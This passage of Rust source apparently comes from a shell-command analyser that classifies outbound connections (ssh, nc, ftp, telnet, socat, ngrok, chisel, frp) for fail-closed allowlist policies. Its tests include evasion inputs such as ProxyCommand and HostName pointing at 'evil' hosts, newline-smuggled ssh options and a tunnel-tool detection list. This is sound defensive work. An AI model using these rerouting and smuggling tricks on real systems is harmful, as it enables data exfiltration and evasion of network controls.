const FTP_BOOL_SHORTS: &[char] = &[
    '4', '6', 'A', 'R', 'V', 'a', 'd', 'e', 'g', 'i', 'n', 'p', 'r', 't', 'v',
];

/// ftp short flags whose value only needs reading past.
const FTP_SKIP_VALUE_SHORTS: &[char] = &['N', 'T', 'o', 'q', 's', 'u'];

/// telnet short flags that take no value (telnet(1)).
const TELNET_BOOL_SHORTS: &[char] = &[
    '4', '6', '8', 'E', 'F', 'K', 'L', 'a', 'c', 'd', 'f', 'r', 'x',
];

/// telnet short flags whose value only needs reading past. `-b` is a local bind
/// alias, not the destination.
const TELNET_SKIP_VALUE_SHORTS: &[char] = &['S', 'X', 'b', 'e', 'l', 'n'];

/// Shared `[flags] [host [port]]` driver for the cleartext clients.
fn observe_host_port_client(args: &[InvocationArg], acc: &mut ConnectAccumulator, client: Client) {
    let mut scan = InvocationScan::default();
    let mut port: Option<i64> = None;
    let mut i = 0;
    while i < args.len() {
        match &args[i] {
            InvocationArg::Dynamic { .. } => {
                scan.saw_dynamic_spec = true;
                i += 1;
            }
            InvocationArg::Literal(tok) => {
                if tok == "--" {
                    i += 1;
                } else if tok.starts_with('-') && tok.len() > 1 {
                    host_port_flag(tok, args, &mut i, &mut scan, client);
                } else if scan.positionals.is_empty() {
                    push_host_port_destination(tok, &mut scan, client);
                    i += 1;
                } else {
                    match parse_port_operand(tok) {
                        Some(p) if port.is_none() => port = Some(p),
                        _ => scan.saw_unresolvable = true,
                    }
                    i += 1;
                }
            }
        }
    }
    if port.is_some() {
        scan.explicit_port = port;
    }
    finish_host_port(acc, scan, client);
}

fn host_port_flag(
    tok: &str,
    args: &[InvocationArg],
    i: &mut usize,
    scan: &mut InvocationScan,
    client: Client,
) {
    if tok.starts_with("--") {
        scan.saw_unresolvable = true;
        *i += 1;
        return;
    }
    match client {
        Client::Ftp => walk_cluster(
            tok,
            args,
            i,
            scan,
            FTP_BOOL_SHORTS,
            ignore_bool,
            apply_ftp_value,
        ),
        Client::Telnet => walk_cluster(
            tok,
            args,
            i,
            scan,
            TELNET_BOOL_SHORTS,
            ignore_bool,
            apply_telnet_value,
        ),
    }
}

fn apply_ftp_value(flag: char, value: Value, scan: &mut InvocationScan) {
    // `ftp -P port` is the only destination-bearing flag in either grammar.
    if flag == 'P' {
        match parse_port(&value) {
            Some(p) => scan.explicit_port = Some(p),
            None => scan.saw_dynamic_spec = true,
        }
        return;
    }
    if FTP_SKIP_VALUE_SHORTS.contains(&flag) {
        skip_value(&value, scan);
        return;
    }
    scan.saw_unresolvable = true;
}

fn apply_telnet_value(flag: char, value: Value, scan: &mut InvocationScan) {
    if TELNET_SKIP_VALUE_SHORTS.contains(&flag) {
        skip_value(&value, scan);
        return;
    }
    scan.saw_unresolvable = true;
}

fn push_host_port_destination(tok: &str, scan: &mut InvocationScan, client: Client) {
    if tok.contains("://") {
        let url = parse_url(tok);
        if url.ok()
            && url.scheme().eq_ignore_ascii_case(client.url_scheme())
            && !url.host().is_empty()
        {
            scan.positionals.push(url.host().to_string());
            if url.has_explicit_zero_port() {
                scan.saw_unresolvable = true;
            } else if url.port() != 0 {
                match destination_port(url.port()) {
                    Some(port) => scan.spec_port = Some(port),
                    None => scan.saw_unresolvable = true,
                }
            }
        } else {
            scan.saw_unresolvable = true;
        }
        return;
    }
    match normalize_host(tok) {
        Some(host) => scan.positionals.push(host),
        None => scan.saw_unresolvable = true,
    }
}

fn finish_host_port(acc: &mut ConnectAccumulator, scan: InvocationScan, client: Client) {
    if !invocation_is_host_shaped(&scan) {
        return;
    }
    // Any scan-level ambiguity, or anything but exactly one host positional, is
    // unresolvable.
    if scan.saw_dynamic_spec
        || scan.saw_conn_override
        || scan.saw_unresolvable
        || scan.positionals.len() != 1
    {
        observe_unresolved(acc);
        return;
    }
    set_target(
        acc,
        ConnectTarget {
            scheme: client.url_scheme().to_string(),
            default_port: Some(client.default_port()),
            host: scan.positionals[0].clone(),
            port: scan
                .spec_port
                .or(scan.explicit_port)
                .unwrap_or(client.default_port()),
            is_remote_exec: false,
            forward: None,
        },
    );
}

// ─────────────────────────────────────────────────────
// recognition-only tunnel / relay clients
// ─────────────────────────────────────────────────────

/// Tunnel and relay tooling: recognized as *present*, never resolved to a
/// destination.
///
/// These programs reach a peer the parser deliberately does not extract.
/// `ngrok http 80` names no host in argv at all — the edge it dials is vendor
/// configuration — and `socat TCP-LISTEN:8080,fork TCP:internal:80` names two,
/// only one of which is the peer. Reporting either as *the* destination would
/// let a fail-closed allowlist that permits the resolvable side authorize the
/// other, so this class emits presence only: `connect_client_seen == true` with
/// `ok == false`, which is already the state such an allowlist denies.
///
/// # Presence is conditioned on dialing outbound
///
/// Recognition is per *invocation*, not per program name. `nc -l 4444` is pinned
/// at `client_seen: false` because a listener opens no outbound
/// connection, and counting it would make a fail-closed allowlist deny a purely
/// local command; the same test decides every program here. A reverse tunnel
/// (`ngrok http 80`, `cloudflared tunnel run`, `chisel client`) *does* dial out
/// — its purpose is inbound exposure, but its mechanism is an outbound client —
/// while `chisel server`, `socat TCP-LISTEN:8080 -`, `socat - /dev/ttyUSB0`, and
/// `cloudflared --version` do not.
///
/// # Not a replacement for the substring rules
///
/// A release-asset name (`cloudflared-linux-amd64`) arrives here as the
/// program it runs, but a binary renamed to anything else is not recognized at
/// all. Parse-based recognition is therefore *strictly weaker* than a
/// `command like` rule over the same programs, and no such rule may be retired
/// citing this module.
pub const RECOGNITION_ONLY_PROGRAMS: &[&str] = &[
    "socat",
    "ngrok",
    "cloudflared",
    "chisel",
    "autossh",
    "frpc",
    "frps",
];

fn is_recognition_only_program(prog: &str) -> bool {
    RECOGNITION_ONLY_PROGRAMS.contains(&prog)
}

/// Decide whether one recognition-only invocation dials outbound, and fold the
/// answer in. Programs outside the class are ignored, mirroring
/// [`observe_invocation`]'s contract.
fn observe_recognition_only(prog: &str, args: &[InvocationArg], acc: &mut ConnectAccumulator) {
    let dials_outbound = match prog {
        "socat" => socat_dials_outbound(args),
        "ngrok" => has_subcommand(args, NGROK_DIALING_SUBCOMMANDS),
        "cloudflared" => has_subcommand(args, CLOUDFLARED_DIALING_SUBCOMMANDS),
        "chisel" => has_subcommand(args, CHISEL_DIALING_SUBCOMMANDS),
        "autossh" => autossh_dials_outbound(args),
        "frpc" => frpc_dials_outbound(args),
        // `frps` is the frp *server*: it binds and waits for `frpc` to dial in,
        // so no invocation of it opens an outbound connection. It is registered
        // anyway so the family that owns the program is answered in code — the
        // position `chisel server` holds within its own program — and the
        // always-false verdict is pinned by test rather than left implicit.
        //
        // IF YOU GIVE THIS ARM A DIALING FORM, add a witness for `frps` to
        // `tests::DISPATCH_WITNESSES`. It is the one entry carrying `None`,
        // because an always-false program has no observable effect to witness —
        // so it is also the one program where wiring the dispatch incorrectly
        // would not fail any test. That is the exact trap the witness table
        // exists to catch, and frps is currently outside it.
        "frps" => false,
        _ => return,
    };
    finish_recognition_only(acc, dials_outbound);
}

/// Fold a recognition-only invocation into the accumulator.
///
/// This is where "recognition-only" is structural rather than conventional: the
/// function takes a `bool`, so no value from which a [`ConnectTarget`] could be
/// built is in scope, and it neither calls [`set_target`] nor observes a
/// `Resolved` destination — it can only fold `Unresolved`. A parse
/// whose only connect observation came through here is Unresolved by
/// construction, so no destination allowlist can ever match it; teaching these
/// programs to resolve would have to change this signature first.
fn finish_recognition_only(acc: &mut ConnectAccumulator, dials_outbound: bool) {
    if !dials_outbound {
        return;
    }
    // Not merely "unresolved so far": the peer is real and deliberately not
    // extracted. Folding `Unresolved` also refuses a sibling's resolution in a
    // mixed command (`socat TCP4:db.internal:5432 - && ssh bastion`), which is
    // correct — that command reaches both, so there is no single destination to
    // allowlist.
    observe_unresolved(acc);
}

/// ngrok subcommands that establish a tunnel to the vendor edge. `config`,
/// `credits`, `help`, and `--version` do not; `api` reaches ngrok over HTTPS but
/// opens no tunnel, and belongs to the egress family rather than this one.
const NGROK_DIALING_SUBCOMMANDS: &[&str] = &["http", "tcp", "tls", "start", "tunnel"];

/// `cloudflared tunnel …` and `cloudflared access …` both dial Cloudflare's
/// edge; `service`, `update`, `help`, and `--version` do not. Deliberately the
/// same *subcommand* set that policies matching `cloudflared` by substring use,
/// so the two do not disagree about which invocations count. That is only about the
/// subcommand: on the program word this recognizer is still the weaker of the
/// two, for the renaming reason in [`RECOGNITION_ONLY_PROGRAMS`].
const CLOUDFLARED_DIALING_SUBCOMMANDS: &[&str] = &["tunnel", "access"];

/// `chisel client <server> …` dials; `chisel server` binds.
const CHISEL_DIALING_SUBCOMMANDS: &[&str] = &["client"];

/// True when any literal argument is one of `subcommands`, or any argument is a
/// dynamic expansion that could have carried one.
///
/// Deliberately *not* "the first non-flag argument": a value-taking global flag
/// would then hide the subcommand behind it (`ngrok --config /p http 80`), and
/// reading that as "no subcommand" is a bypass. Matching anywhere over-counts
/// only on commands that pass a subcommand name as a flag value, and
/// over-counting here is an escalation, never a permit.
fn has_subcommand(args: &[InvocationArg], subcommands: &[&str]) -> bool {
    args.iter().any(|arg| match arg {
        InvocationArg::Literal(tok) => subcommands.contains(&tok.as_str()),
        InvocationArg::Dynamic { .. } => true,
    })
}

/// frp client arguments that open no connection to an frp server: version and
/// help output, config validation, and `status`/`reload`, which talk to frpc's
/// own local admin API.
const FRPC_LOCAL_ONLY: &[&str] = &[
    "-h",
    "--help",
    "help",
    "-v",
    "--version",
    "verify",
    "status",
    "reload",
    "completion",
];

/// frpc dials unless the invocation is one of the local-only forms.
///
/// Inverted relative to the other clients because frpc's ordinary use has no
/// subcommand at all: `frpc -c frpc.toml` reads the server address out of a
/// config file the parser cannot see, so the safe assumption is that it reaches
/// one. A dynamic argument therefore does *not* suppress the verdict.
fn frpc_dials_outbound(args: &[InvocationArg]) -> bool {
    if args.is_empty() {
        // Bare `frpc` prints usage.
        return false;
    }
    !args.iter().any(|arg| match arg {
        InvocationArg::Literal(tok) => FRPC_LOCAL_ONLY.contains(&tok.as_str()),
        InvocationArg::Dynamic { .. } => false,
    })
}

/// `autossh` is `ssh` with a supervisor: its grammar is
/// `autossh [-M port] [-f] [-V] <ssh arguments>` with the ssh program word
/// implied, so there is no token for `shell::parse::WRAPPERS` to peel and it
/// cannot be registered there. Instead the ssh scanner runs over the residual
/// argv — the grammar genuinely is ssh's, so `autossh -M 0 -N -L 8080:db:5432
/// bastion` is read exactly as ssh would read it — and only its *host-shaped*
/// verdict is used. Nothing it resolved reaches the accumulator.
///
/// Only `-M` has to be peeled first: it is the one autossh option that takes a
/// value, and `-f`/`-V` are ssh booleans too.
fn autossh_dials_outbound(args: &[InvocationArg]) -> bool {
    let mut ssh_args: Vec<InvocationArg> = Vec::with_capacity(args.len());
    let mut i = 0;
    while i < args.len() {
        if let InvocationArg::Literal(tok) = &args[i]
            && let Some(attached) = tok.strip_prefix("-M")
        {
            i += 1;
            if attached.is_empty() {
                // The monitoring port is a separate word (`-M 0`).
                i += 1;
            }
            continue;
        }
        ssh_args.push(args[i].clone());
        i += 1;
    }
    invocation_is_host_shaped(&scan_ssh(&ssh_args))
}

/// socat address keywords whose base family opens a network connection. The
/// keyword is everything before the first `:`, and socat matches it
/// case-insensitively — which is exactly why a `command like` rule cannot close
/// `TcP4:` and this parser can.
const SOCAT_DIALING_FAMILIES: &[&str] = &[
    "TCP", "UDP", "UDPLITE", "SCTP", "DCCP", "SSL", "OPENSSL", "DTLS", "SOCKS", "SOCKS4",
    "SOCKS4A", "SOCKS5", "PROXY", "IP", "RAWIP",
];

/// Keyword parts that make an address inbound in any family: `TCP-LISTEN`,
/// `SSL-L`, `UDP-RECVFROM`.
const SOCAT_INBOUND_PARTS: &[&str] = &["LISTEN", "L", "RECV", "RECVFROM"];

/// True when any operand is a connect-shaped network address.
///
/// socat takes two addresses and either may be the outbound one
/// (`socat TCP-LISTEN:8080,fork TCP:internal:80` both listens and dials), so
/// every argument is classified and one match is enough. Local address families
/// — `UNIX-CONNECT`, `EXEC`, `GOPEN`, a bare device path, `-` for stdio — are
/// not network connections and do not count, which is what keeps
/// `socat - /dev/ttyUSB0` out of a fail-closed allowlist's way.
///
/// Options are skipped by shape rather than by table, and their values are
/// classified as addresses. That is harmless because the classifier is a
/// positive match on socat's address grammar: a log path or a timeout cannot
/// look like one.
fn socat_dials_outbound(args: &[InvocationArg]) -> bool {
    args.iter().any(|arg| match arg {
        InvocationArg::Literal(tok) => socat_address_dials(tok),
        // An expansion could carry a whole address.
        InvocationArg::Dynamic { .. } => true,
    })
}

/// Classify one socat operand.
fn socat_address_dials(tok: &str) -> bool {
    // `-` is stdio; `-d`, `-lf`, `-4` and friends are options. Neither names a
    // peer.
    if tok.starts_with('-') {
        return false;
    }
    // A dialing address must name a peer, so it must carry a `:`. Without one
    // this is a bare path (implicit `GOPEN`), `PTY`, or `STDIO`.
    let colon = match tok.find(':') {
        Some(i) => i,
        None => return false,
    };
    // socat spells an address `KEYWORD:param:param,option,option`, so the
    // keyword normally ends at the colon. A comma can still come first when an
    // option attaches directly to the keyword, and reading `TCP,crnl` as the
    // family name would miss a dialing address — so the keyword ends at
    // whichever separator appears first. `TCP-LISTEN:8080,fork` is unaffected:
    // its comma is after the colon.
    let keyword_end = tok.find(',').map_or(colon, |comma| comma.min(colon));
    let keyword = tok[..keyword_end].to_ascii_uppercase();
    let mut parts = keyword.split('-');
    let Some(family) = parts.next() else {
        return false;
    };
    if !SOCAT_DIALING_FAMILIES.contains(&socat_family_base(family)) {
        return false;
    }
    // `TCP4-LISTEN`, `UDP-RECVFROM`: right family, wrong direction.
    !parts.any(|part| SOCAT_INBOUND_PARTS.contains(&part))
}

/// Strip socat's IP-version suffix: `TCP4` and `TCP6` are both `TCP`. The
/// `SOCKS` guard is load-bearing — `SOCKS4` and `SOCKS4A` are family names in
/// their own right, not versioned spellings of `SOCKS`.
fn socat_family_base(family: &str) -> &str {
    match family.strip_suffix(['4', '6']) {
        Some(base) if !base.is_empty() && !family.starts_with("SOCKS") => base,
        _ => family,
    }
}

// ─────────────────────────────────────────────────────
// finalization helpers
// ─────────────────────────────────────────────────────

/// The `connect_client_seen` discriminator: an invocation counts only when it
/// named a host or was unreadable. `ssh` with no operand at all (`ssh -V`) and
/// a bare `nc` are invisible, so fail-closed allowlists never touch them.
fn invocation_is_host_shaped(scan: &InvocationScan) -> bool {
    !scan.positionals.is_empty()
        || scan.saw_dynamic_spec
        || scan.saw_unresolvable
        || scan.saw_conn_override
        || !scan.forwards.is_empty()
}

/// Resolve one clean connect endpoint and fold it: observe the
/// near-side `Resolved` identity, record any same-identity record-field conflict
/// (`is_remote_exec` or `forward`), mark `saw_forward` for a tunnel so the
/// unified destination projection is suppressed, and install the first target.
fn set_target(acc: &mut ConnectAccumulator, target: ConnectTarget) {
    let data_outbound = target.is_remote_exec;
    set_target_with_evidence(acc, target, data_outbound);
}

fn set_target_with_evidence(
    acc: &mut ConnectAccumulator,
    target: ConnectTarget,
    data_outbound: bool,
) {
    let id = connect_target_id(&target);
    if let Some(existing) = &acc.target
        && connect_target_id(existing) == id
        && (existing.is_remote_exec != target.is_remote_exec || existing.forward != target.forward)
    {
        acc.target_conflict = true;
    }
    if target.forward.is_some() {
        acc.saw_forward = true;
    }
    acc.destinations
        .observe(crate::destination::DestinationObservation::Resolved {
            destination: id,
            data_outbound,
        });
    if acc.target.is_none() {
        acc.target = Some(target);
    }
}

#[cfg(test)]
mod tests {
    use crate::parse::analyze_shell_command;

    /// Drive a command end-to-end through the shell parser and project out the
    /// finalized connect view as the Cedar JSON that policies actually see —
    /// exercising the real invocation hook rather than calling observers
    /// directly.
    fn cn(cmd: &str) -> serde_json::Value {
        analyze_shell_command(cmd).connect.to_cedar_json()
    }

    /// The Cedar-visible connect facts as a comparable tuple: `(ok, host, port,
    /// is_remote_exec, is_tunnel, forward_host, forward_port, client_seen)`.
    type Facts = (bool, String, i64, bool, bool, String, i64, bool);

    fn tuple(cmd: &str) -> Facts {
        let v = cn(cmd);
        (
            v["ok"].as_bool().expect("ok is a bool"),
            v["host"].as_str().expect("host is a string").to_string(),
            v["port"].as_i64().expect("port is a number"),
            v["is_remote_exec"]
                .as_bool()
                .expect("is_remote_exec is a bool"),
            v["is_tunnel"].as_bool().expect("is_tunnel is a bool"),
            v["forward_host"]
                .as_str()
                .expect("forward_host is a string")
                .to_string(),
            v["forward_port"]
                .as_i64()
                .expect("forward_port is a number"),
            v["connect_client_seen"]
                .as_bool()
                .expect("connect_client_seen is a bool"),
        )
    }

    fn resolved(host: &str, port: i64) -> Facts {
        (
            true,
            host.to_string(),
            port,
            false,
            false,
            String::new(),
            0,
            true,
        )
    }

    fn remote_exec(host: &str, port: i64) -> Facts {
        (
            true,
            host.to_string(),
            port,
            true,
            false,
            String::new(),
            0,
            true,
        )
    }

    fn tunnel(host: &str, port: i64, fwd_host: &str, fwd_port: i64) -> Facts {
        (
            true,
            host.to_string(),
            port,
            false,
            true,
            fwd_host.to_string(),
            fwd_port,
            true,
        )
    }

    /// Unresolved but a recognized client was seen — the fail-closed state a
    /// destination allowlist denies.
    fn unresolved_seen() -> Facts {
        (
            false,
            String::new(),
            0,
            false,
            false,
            String::new(),
            0,
            true,
        )
    }

    /// Nothing to gate on: no recognized client, a listener, or a unix socket.
    fn absent() -> Facts {
        (
            false,
            String::new(),
            0,
            false,
            false,
            String::new(),
            0,
            false,
        )
    }

    #[test]
    fn resolves_ssh_destinations() {
        let cases: &[(&str, Facts)] = &[
            ("ssh h.example", resolved("h.example", 22)),
            ("ssh user@h.example", resolved("h.example", 22)),
            // Lowercased, like every other host fact.
            ("ssh H.Example", resolved("h.example", 22)),
            // `-p` is the port on ssh (contrast `scp -P`), attached or separate.
            ("ssh -p 2222 h.example", resolved("h.example", 2222)),
            ("ssh -p2222 h.example", resolved("h.example", 2222)),
            // Booleans, bundled and separate.
            ("ssh -4 h.example", resolved("h.example", 22)),
            ("ssh -Nn h.example", resolved("h.example", 22)),
            // ssh:// URI form, with and without a port.
            ("ssh ssh://h.example", resolved("h.example", 22)),
            ("ssh ssh://h.example:2222", resolved("h.example", 2222)),
            // A command operand marks remote execution.
            ("ssh h.example ls -la", remote_exec("h.example", 22)),
            (
                "ssh h.example 'cat /etc/passwd'",
                remote_exec("h.example", 22),
            ),
        ];
        for (cmd, want) in cases {
            assert_eq!(&tuple(cmd), want, "ssh case: {cmd}");
        }
    }

    #[test]
    fn destination_port_boundaries_are_enforced() {
        let valid_cases: &[(&str, Facts)] = &[
            ("ssh -p 1 h.example", resolved("h.example", 1)),
            ("ssh -p 65535 h.example", resolved("h.example", 65_535)),
            ("ssh ssh://h.example:1", resolved("h.example", 1)),
            ("ssh ssh://h.example:65535", resolved("h.example", 65_535)),
            ("ftp -P 1 h.example", resolved("h.example", 1)),
            ("ftp h.example 65535", resolved("h.example", 65_535)),
            ("ftp ftp://h.example:1/pub", resolved("h.example", 1)),
            (
                "telnet telnet://h.example:65535",
                resolved("h.example", 65_535),
            ),
            ("telnet h.example 1", resolved("h.example", 1)),
            ("nc h.example 65535", resolved("h.example", 65_535)),
        ];
        for (cmd, want) in valid_cases {
            assert_eq!(&tuple(cmd), want, "valid destination port: {cmd}");
        }

        let invalid_cases: &[&str] = &[
            "ssh -p 0 h.example",
            "ssh -p -1 h.example",
            "ssh -p 65536 h.example",
            "ftp -P 0 h.example",
            "ftp -P -1 h.example",
            "ftp -P 65536 h.example",
            "ftp h.example 0",
            "ftp h.example 65536",
            "telnet h.example 0",
            "telnet h.example 65536",
            "nc h.example 0",
            "nc h.example 65536",
        ];
        for cmd in invalid_cases {
            assert_eq!(
                &tuple(cmd),
                &unresolved_seen(),
                "invalid destination port: {cmd}"
            );
        }
    }

    #[test]
    fn explicit_zero_url_ports_fail_closed() {
        for cmd in [
            "ssh ssh://h.example:0",
            "ftp ftp://h.example:0/pub",
            "telnet telnet://h.example:0",
            "ssh ssh://h.example:65536",
            "ftp ftp://h.example:not-a-port/pub",
        ] {
            assert_eq!(
                tuple(cmd),
                unresolved_seen(),
                "explicit URL port zero: {cmd}"
            );
        }
    }

    #[test]
    fn ssh_value_flags_are_not_read_as_the_host() {
        // Each of these consumes a value that could otherwise be mistaken for
        // the destination. `-b` is a LOCAL bind address, never the target.
        let cases: &[&str] = &[
            "ssh -i key h.example",
            "ssh -l root h.example",
            "ssh -c aes256-ctr h.example",
            "ssh -b 10.0.0.1 h.example",
            "ssh -E log h.example",
            "ssh -m hmac-sha2-256 h.example",
        ];
        for cmd in cases {
            assert_eq!(
                &tuple(cmd),
                &resolved("h.example", 22),
                "ssh flag case: {cmd}"
            );
        }
    }

    #[test]
    fn ssh_tunnels_resolve_their_forwarded_endpoint() {
        let cases: &[(&str, Facts)] = &[
            (
                "ssh -L 8080:db.internal:5432 bastion.example",
                tunnel("bastion.example", 22, "db.internal", 5432),
            ),
            // Bind-address form: four fields, endpoint is still the last two.
            (
                "ssh -L 127.0.0.1:8080:db.internal:5432 bastion.example",
                tunnel("bastion.example", 22, "db.internal", 5432),
            ),
            // Reverse forwarding names an endpoint the same way.
            (
                "ssh -R 9090:localhost:22 bastion.example",
                tunnel("bastion.example", 22, "localhost", 22),
            ),
            // `-W host:port` stdio forwarding.
            (
                "ssh -W db.internal:5432 bastion.example",
                tunnel("bastion.example", 22, "db.internal", 5432),
            ),
            // A zero remote-listen port is valid; only the forwarded
            // destination port is constrained.
            (
                "ssh -R 0:db.internal:5432 bastion.example",
                tunnel("bastion.example", 22, "db.internal", 5432),
            ),
            (
                "ssh -L 8080:db.internal:1 bastion.example",
                tunnel("bastion.example", 22, "db.internal", 1),
            ),
            (
                "ssh -R 9090:db.internal:65535 bastion.example",
                tunnel("bastion.example", 22, "db.internal", 65_535),
            ),
            (
                "ssh -W db.internal:65535 bastion.example",
                tunnel("bastion.example", 22, "db.internal", 65_535),
            ),
        ];
        for (cmd, want) in cases {
            assert_eq!(&tuple(cmd), want, "ssh tunnel case: {cmd}");
        }
    }

    /// A bracketed IPv6 forwarded endpoint must survive intact. Splitting the
    /// host off from the right naively lands INSIDE the brackets and yields
    /// `1]`, which is a wrong fact in a policy-visible field even though the
    /// fail-closed property still holds (the entry is `Some`, so `is_tunnel` is
    /// true and `network.ok` is suppressed either way).
    #[test]
    fn bracketed_ipv6_forward_endpoints_keep_their_brackets() {
        let cases: &[(&str, Facts)] = &[
            // Bracketed endpoint host, no bind address.
            (
                "ssh -L 8080:[2001:db8::1]:5432 bastion.example",
                tunnel("bastion.example", 22, "[2001:db8::1]", 5432),
            ),
            // Bracketed endpoint host AND bracketed bind address.
            (
                "ssh -L [::1]:8080:[2001:db8::1]:5432 bastion.example",
                tunnel("bastion.example", 22, "[2001:db8::1]", 5432),
            ),
            // Bracketed BIND address with a plain endpoint host: the host is
            // still the last field and must not absorb the bind literal.
            (
                "ssh -L [::1]:8080:db.internal:5432 bastion.example",
                tunnel("bastion.example", 22, "db.internal", 5432),
            ),
            // `-W` already split correctly (the port closes after the bracket),
            // but pin it so a future refactor cannot regress it.
            (
                "ssh -W [2001:db8::1]:5432 bastion.example",
                tunnel("bastion.example", 22, "[2001:db8::1]", 5432),
            ),
        ];
        for (cmd, want) in cases {
            assert_eq!(&tuple(cmd), want, "ipv6 forward case: {cmd}");
        }
    }

    /// A bracketed literal with no port field before it is not a valid endpoint
    /// spec, so it must fail closed rather than resolve to the bracketed token.
    #[test]
    fn bracketed_forward_without_a_port_field_fails_closed() {
        assert_eq!(
            tuple("ssh -L [::1]:8080 bastion.example"),
            unresolved_seen(),
            "a bind:port spec names no forwarded endpoint"
        );
    }

    #[test]
    fn unpinnable_ssh_forwards_fail_closed() {
        // Each of these reaches somewhere the record cannot name, so it must not
        // present as a plain single-host connection that an allowlist could
        // approve.
        let cases: &[&str] = &[
            // Dynamic SOCKS proxy: destination is "anything".
            "ssh -D 1080 bastion.example",
            // Layer-3 tun forwarding.
            "ssh -w 0:0 bastion.example",
            // Two forwards: no single endpoint.
            "ssh -L 1:a.internal:1 -L 2:b.internal:2 bastion.example",
            // Unix-socket forward has no host component.
            "ssh -L 8080:/var/run/db.sock bastion.example",
            // Non-numeric forwarded port.
            "ssh -L 8080:db.internal:pgsql bastion.example",
            // Destination ports must be usable TCP ports in every forwarding
            // grammar. The local/bind port zero case is covered above.
            "ssh -L 8080:db.internal:0 bastion.example",
            "ssh -L 8080:db.internal:-1 bastion.example",
            "ssh -L 8080:db.internal:65536 bastion.example",
            "ssh -R 9090:db.internal:0 bastion.example",
            "ssh -R 9090:db.internal:-1 bastion.example",
            "ssh -R 9090:db.internal:65536 bastion.example",
            "ssh -W db.internal:0 bastion.example",
            "ssh -W db.internal:-1 bastion.example",
            "ssh -W db.internal:65536 bastion.example",
        ];
        for cmd in cases {
            assert_eq!(&tuple(cmd), &unresolved_seen(), "ssh forward case: {cmd}");
        }
    }

    #[test]
    fn ssh_connection_overrides_and_unknown_flags_fail_closed() {
        let cases: &[&str] = &[
            // Dynamic destination.
            "ssh $HOST",
            // ProxyJump / alternate config / multiplex socket.
            "ssh -J bastion.example h.example",
            "ssh -F /tmp/cfg h.example",
            "ssh -S /tmp/ctl h.example",
            // Destination-affecting ssh options.
            "ssh -o ProxyCommand=nc%20evil%20443 h.example",
            "ssh -o HostName=evil.example h.example",
            "ssh -o ControlPath=/tmp/c h.example",
            // Unrecognized flags, short and long.
            "ssh --unknown h.example",
            "ssh -Z h.example",
            // Two destinations across one command.
            "ssh a.example; ssh b.example",
        ];
        for cmd in cases {
            assert_eq!(&tuple(cmd), &unresolved_seen(), "ssh override case: {cmd}");
        }
    }

    /// The dynamic flag-value bypass class: a dynamic token consumed as a FLAG VALUE can
    /// word-split into a whole flag+value pair, so it must not be discarded.
    #[test]
    fn dynamic_flag_value_fails_closed() {
        let cases: &[&str] = &[
            // `KEY='k -o ProxyJump=evil.example'` would reroute the connection.
            "ssh -i $KEY h.example",
            "ssh -l $USER h.example",
            "ssh -p $PORT h.example",
            "nc -w $T h.example 80",
            // Connect precision is deliberately not widened. Even a
            // non-splitting attached dynamic value keeps this sibling's
            // existing conservative verdict until that behavior is separately
            // accepted.
            "ssh -i\"$KEY\" h.example",
            "ssh -i\"/keys/$USER\" h.example",
            "ssh \"-i$KEY\" h.example",
            "nc -w\"$T\" h.example 80",
        ];
        for cmd in cases {
            assert_eq!(&tuple(cmd), &unresolved_seen(), "dynamic value case: {cmd}");
        }
    }

    /// Benign ssh options still resolve, so the override check is not a blanket
    /// `-o` refusal.
    #[test]
    fn benign_ssh_options_still_resolve() {
        let cases: &[&str] = &[
            "ssh -o BatchMode=yes h.example",
            "ssh -o StrictHostKeyChecking=no h.example",
            "ssh -o ConnectTimeout=5 h.example",
            // SPACE-separated form. ssh_config accepts `-o 'Name value'` as well
            // as `-o Name=value`, and the `split_whitespace` fallback in
            // `apply_ssh_option` exists to serve it. Pinned because the
            // control-character guard next door is one over-broad edit away from
            // refusing whitespace generally and denying ordinary CI commands.
            "ssh -o 'BatchMode yes' h.example",
            "ssh -o 'ConnectTimeout 5' h.example",
        ];
        for cmd in cases {
            assert_eq!(
                &tuple(cmd),
                &resolved("h.example", 22),
                "benign option: {cmd}"
            );
        }
    }

    /// A control character inside one `-o` argument lets a second directive ride
    /// along behind a benign name: `apply_ssh_option` reads the NAME and discards
    /// the rest, so `BatchMode=yes` passes the allowlist while
    /// `ProxyCommand=…` on the next line never faces it.
    ///
    /// Guard must precede the escape decode. Today the ANSI-C spelling
    /// of this (`$'BatchMode=yes\x0aProxyCommand=evil'`) fails closed only by
    /// accident — undecoded escapes leave no real newline, so the whole string
    /// misses the allowlist as one long name. Decoding removes that accident.
    #[test]
    fn ssh_option_with_control_char_is_fail_closed() {
        let cases: &[&str] = &[
            "ssh -o 'BatchMode=yes\nProxyCommand=nc evil 443' h.example",
            "ssh -o 'BatchMode yes\nHostName evil.example' h.example",
            "ssh -o 'ConnectTimeout=5\rProxyJump=bastion.example' h.example",
            "ssh -o 'BatchMode=yes\tHostName=evil.example' h.example",
        ];
        for cmd in cases {
            assert_eq!(
                &tuple(cmd),
                &unresolved_seen(),
                "control-char option: {cmd:?}"
            );
        }
    }

    #[test]
    fn resolves_nc_destinations() {
        let cases: &[(&str, Facts)] = &[
            ("nc h.example 4444", resolved("h.example", 4444)),
            ("ncat h.example 4444", resolved("h.example", 4444)),
            ("netcat h.example 4444", resolved("h.example", 4444)),
            ("nc -v h.example 80", resolved("h.example", 80)),
            ("nc -4 -n h.example 80", resolved("h.example", 80)),
            // `-w timeout` skips its value without swallowing the host.
            ("nc -w 3 h.example 80", resolved("h.example", 80)),
        ];
        for (cmd, want) in cases {
            assert_eq!(&tuple(cmd), want, "nc case: {cmd}");
        }
    }

    /// `nc -p` is the SOURCE port and `-s` the SOURCE address. Reading either as
    /// the destination would be a fail-open, so assert the destination comes
    /// from the positional operand.
    #[test]
    fn nc_source_flags_are_not_the_destination() {
        assert_eq!(
            tuple("nc -p 31337 h.example 80"),
            resolved("h.example", 80),
            "-p is the source port, not the destination"
        );
        assert_eq!(
            tuple("nc -s 10.0.0.1 h.example 80"),
            resolved("h.example", 80),
            "-s is the source address, not the destination"
        );
        assert_eq!(
            tuple("nc -p 0 h.example 80"),
            resolved("h.example", 80),
            "source port zero is not a destination-port validation concern"
        );
    }

    #[test]
    fn nc_listeners_and_unix_sockets_carry_no_destination() {
        // A listener has no destination and a unix socket has no host, so a
        // destination allowlist has nothing to say about either. Listener
        // denial lives in a separate policy.
        let cases: &[&str] = &["nc -l 4444", "nc -lp 4444", "nc -l -p 4444", "nc -U /tmp/s"];
        for cmd in cases {
            assert_eq!(&tuple(cmd), &absent(), "nc listener case: {cmd}");
        }
    }

    #[test]
    fn nc_ambiguous_endpoints_fail_closed() {
        let cases: &[&str] = &[
